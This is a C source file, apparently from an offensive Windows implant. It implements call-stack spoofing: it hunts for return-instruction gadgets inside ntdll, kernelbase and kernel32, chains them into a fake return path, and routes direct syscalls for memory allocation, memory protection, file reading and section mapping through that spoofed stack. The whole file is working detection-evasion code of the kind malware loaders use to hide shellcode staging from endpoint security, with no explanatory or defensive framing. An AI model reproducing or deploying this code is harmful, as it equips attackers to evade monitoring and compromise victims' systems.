
#include "spoof.h"

#ifdef dbg_on
#define dbg(m) ss_dbg(m)
#else
#define dbg(m) ((void)0)
#endif

#define spoof_kmax 4
#define spoof_chainq 5

#ifndef spoof_bisect
#define spoof_bisect 0x3Fu
#endif
#define bisect_alloc   0x01u
#define bisect_protect 0x02u
#define bisect_file    0x04u
#define bisect_read    0x08u
#define bisect_section 0x10u
#define bisect_map     0x20u

static int g_spoof_ok;

#ifdef stackspoof
void ss_spoof_cont(void);
void* ss_spoof_chain[spoof_chainq];
#endif

#ifdef dbg_on

static void dbg_hex(const char* tag, unsigned long long v) {
    static const char hex[] = "0123456789abcdef";
    const unsigned char* b = (const unsigned char*)&v;
    char out[40];
    int i = 0;
    int j;
    while (*tag && i < 20)
        out[i++] = *tag++;
    out[i++] = ' ';
    for (j = 7; j >= 0; j--) {
        out[i++] = hex[b[j] >> 4];
        out[i++] = hex[b[j] & 15];
    }
    out[i] = 0;
    dbg(out);
}

static void dbg_bits(const char* tag, unsigned int bits) {
    dbg_hex(tag, (unsigned long long)bits);
}
#else
#define dbg_hex(tag, v) ((void)(v))
#define dbg_bits(tag, b) ((void)(b))
#endif

#ifdef stackspoof

typedef struct { unsigned char* s; size_t len; } exec_range_t;

static int ss_exec_ranges(void* mod, exec_range_t* out, int max) {
    unsigned char* base = (unsigned char*)mod;
    IMAGE_DOS_HEADER* dos;
    IMAGE_NT_HEADERS* nt;
    IMAGE_SECTION_HEADER* sec;
    size_t image, tbl;
    WORD nsec, i;
    int n = 0;

    if (!base)
        return 0;
    dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return 0;
    if (dos->e_lfanew <= 0 || dos->e_lfanew >= 0x1000)
        return 0;
    nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return 0;
    image = nt->OptionalHeader.SizeOfImage;
    if (!image)
        return 0;
    sec = (IMAGE_SECTION_HEADER*)((unsigned char*)&nt->OptionalHeader +
                                  nt->FileHeader.SizeOfOptionalHeader);
    nsec = nt->FileHeader.NumberOfSections;
    tbl = (size_t)((unsigned char*)sec - base);
    if (nsec > 96 || tbl >= image || (size_t)nsec * 40 > image - tbl)
        return 0;
    for (i = 0; i < nsec && n < max; i++) {
        size_t start = sec[i].VirtualAddress;
        size_t end = image;
        size_t len = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize
                                             : sec[i].SizeOfRawData;
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE))
            continue;
        if (start >= image)
            continue;
        if (i + 1 < nsec && sec[i + 1].VirtualAddress > start &&
            sec[i + 1].VirtualAddress < end)
            end = sec[i + 1].VirtualAddress;
        if (len > end - start)
            len = end - start;
        out[n].s = base + start;
        out[n].len = len;
        n++;
    }
    return n;
}

static void* ss_find_c3(void* mod, int frac_num) {
    exec_range_t recs[8];
    unsigned char* p;
    size_t win, i;
    if (ss_exec_ranges(mod, recs, 8) < 1 || recs[0].len < 0x400)
        return 0;
    p = recs[0].s + (recs[0].len / 4) * (size_t)frac_num;
    win = recs[0].len / 64;
    if (win < 64)
        win = 64;
    if (win > 0x2000)
        win = 0x2000;
    if ((size_t)(p - recs[0].s) + win + 1 >= recs[0].len)
        return 0;
    for (i = 0; i < win; i++)
        if (p[i] == 0xC3)
            return p + i;
    return 0;
}
#endif

int ss_spoof_init(ctx_t* ctx) {
#ifdef stackspoof

    const unsigned char cand_mod[6] = { 0, 1, 2, 0, 0, 1 };
    const unsigned char cand_str[6] = { 0, 0, 0, 1, 2, 1 };
    void* mod[3];
    void* cand[6];
    void* sites[spoof_kmax];
    int i, nsites = 0, bits = 1;

    if (g_spoof_ok)
        return 0;
    mod[0] = ctx->ntdll;
    mod[1] = ctx->kernelbase;
    mod[2] = ctx->kernel32;

    for (i = 0; i < 6; i++)
        cand[i] = ss_find_c3(mod[cand_mod[i]], cand_str[i]);

    for (i = 0; i < 6 && nsites < spoof_kmax; i++) {
        int j, dup = 0;
        if (!cand[i])
            continue;
        for (j = 0; j < nsites; j++)
            if (sites[j] == cand[i])
                dup = 1;
        if (dup)
            continue;
        sites[nsites++] = cand[i];
        bits |= (2 << cand_mod[i]);
    }
    if (nsites < 3) {
        dbg("spoof_off");
        g_spoof_ok = 0;
        return 1;
    }

    if (nsites == spoof_kmax) {
        for (i = 0; i < spoof_kmax; i++)
            ss_spoof_chain[i] = sites[i];
        ss_spoof_chain[spoof_chainq - 1] = (void*)ss_spoof_cont;
        bits |= 16;
    } else {
        for (i = 0; i < 3; i++)
            ss_spoof_chain[i] = sites[i];
        ss_spoof_chain[3] = (void*)ss_spoof_cont;
        ss_spoof_chain[4] = sites[0];
    }

    g_spoof_ok = 1;
    dbg_bits("spoof_ready", (unsigned int)bits);
    dbg_hex("spoof_c0", (unsigned long long)(uintptr_t)sites[0] & 0xFFFFFFFFull);
    return 0;
#else
    (void)ctx;
    return 1;
#endif
}

int ss_spoof_available(void) {
#ifdef stackspoof
    if (!g_spoof_ok) {
#ifdef dbg_on
        static int g_spoof_skip_traced;
        if (!g_spoof_skip_traced) {
            g_spoof_skip_traced = 1;
            dbg("spoof_skip");
        }
#endif
        return 0;
    }
#endif
    return g_spoof_ok;
}

#ifdef stackspoof

#if spoof_bisect & bisect_alloc
long ss_sp_NtAllocateVirtualMemory(void* h, void** base, unsigned long long zb,
                                   unsigned long long* rsz, unsigned long at,
                                   unsigned long prot) {
    const void* tail[2];
    tail[0] = (const void*)(uintptr_t)at;
    tail[1] = (const void*)(uintptr_t)prot;
    return ss_spoof_call((void*)sl_NtAllocateVirtualMemory, h, base,
                         (void*)(uintptr_t)zb, (void*)rsz, tail, 2);
}
#else
long ss_sp_NtAllocateVirtualMemory(void* h, void** base, unsigned long long zb,
                                   unsigned long long* rsz, unsigned long at,
                                   unsigned long prot) {
    return sl_NtAllocateVirtualMemory(h, base, zb, rsz, at, prot);
}
#endif

#if spoof_bisect & bisect_protect
long ss_sp_NtProtectVirtualMemory(void* h, void** base, unsigned long long* sz,
                                  unsigned long newprot, unsigned long* old) {
    const void* tail[1];
    tail[0] = (const void*)old;
    return ss_spoof_call((void*)sl_NtProtectVirtualMemory, h, base,
                         (void*)sz, (void*)(uintptr_t)newprot, tail, 1);
}
#else
long ss_sp_NtProtectVirtualMemory(void* h, void** base, unsigned long long* sz,
                                  unsigned long newprot, unsigned long* old) {
    return sl_NtProtectVirtualMemory(h, base, sz, newprot, old);
}
#endif

#if spoof_bisect & bisect_file
long ss_sp_NtCreateFile(void** fh, unsigned long access, void* oa, void* iosb,
                        unsigned long long* asz, unsigned long aattr,
                        unsigned long share, unsigned long disp,
                        unsigned long opts, void* ea, unsigned long ealen) {
    const void* tail[7];
    tail[0] = (const void*)asz;
    tail[1] = (const void*)(uintptr_t)aattr;
    tail[2] = (const void*)(uintptr_t)share;
    tail[3] = (const void*)(uintptr_t)disp;
    tail[4] = (const void*)(uintptr_t)opts;
    tail[5] = (const void*)ea;
    tail[6] = (const void*)(uintptr_t)ealen;
    return ss_spoof_call((void*)sl_NtCreateFile, fh, (void*)(uintptr_t)access,
                         oa, iosb, tail, 7);
}
#else
long ss_sp_NtCreateFile(void** fh, unsigned long access, void* oa, void* iosb,
                        unsigned long long* asz, unsigned long aattr,
                        unsigned long share, unsigned long disp,
                        unsigned long opts, void* ea, unsigned long ealen) {
    return sl_NtCreateFile(fh, access, oa, iosb, asz, aattr, share, disp,
                           opts, ea, ealen);
}
#endif

#if spoof_bisect & bisect_read
long ss_sp_NtReadFile(void* h, void* ev, void* apc, void* apcctx, void* iosb,
                      void* buf, unsigned long len, void* off, void* key,
                      long wait) {
    const void* tail[6];
    tail[0] = (const void*)iosb;
    tail[1] = (const void*)buf;
    tail[2] = (const void*)(uintptr_t)len;
    tail[3] = (const void*)off;
    tail[4] = (const void*)key;
    tail[5] = (const void*)(uintptr_t)(unsigned long)wait;
    return ss_spoof_call((void*)sl_NtReadFile, h, ev, apc, apcctx, tail, 6);
}
#else
long ss_sp_NtReadFile(void* h, void* ev, void* apc, void* apcctx, void* iosb,
                      void* buf, unsigned long len, void* off, void* key,
                      long wait) {
    return sl_NtReadFile(h, ev, apc, apcctx, iosb, buf, len, off, key, wait);
}
#endif

#if spoof_bisect & bisect_section
long ss_sp_NtCreateSection(void** sh, unsigned long access, void* oa,
                           unsigned long long* maxsz, unsigned long prot,
                           unsigned long attr, void* file) {
    const void* tail[3];
    tail[0] = (const void*)(uintptr_t)prot;
    tail[1] = (const void*)(uintptr_t)attr;
    tail[2] = (const void*)file;
    return ss_spoof_call((void*)sl_NtCreateSection, sh,
                         (void*)(uintptr_t)access, oa, (void*)maxsz, tail, 3);
}
#else
long ss_sp_NtCreateSection(void** sh, unsigned long access, void* oa,
                           unsigned long long* maxsz, unsigned long prot,
                           unsigned long attr, void* file) {
    return sl_NtCreateSection(sh, access, oa, maxsz, prot, attr, file);
}
#endif

#if spoof_bisect & bisect_map
long ss_sp_NtMapViewOfSection(void* sec, void* proc, void** base,
                              unsigned long long zb, unsigned long long cmin,
                              unsigned long long* cmax,
                              unsigned long long* vsz, unsigned long* inz,
                              unsigned long align, unsigned long attr) {
    const void* tail[6];
    tail[0] = (const void*)(uintptr_t)cmin;
    tail[1] = (const void*)cmax;
    tail[2] = (const void*)vsz;
    tail[3] = (const void*)inz;
    tail[4] = (const void*)(uintptr_t)align;
    tail[5] = (const void*)(uintptr_t)attr;
    return ss_spoof_call((void*)sl_NtMapViewOfSection, sec, proc, base,
                         (void*)zb, tail, 6);
}
#else
long ss_sp_NtMapViewOfSection(void* sec, void* proc, void** base,
                              unsigned long long zb, unsigned long long cmin,
                              unsigned long long* cmax,
                              unsigned long long* vsz, unsigned long* inz,
                              unsigned long align, unsigned long attr) {
    return sl_NtMapViewOfSection(sec, proc, base, zb, cmin, cmax, vsz, inz,
                                 align, attr);
}
#endif
#endif
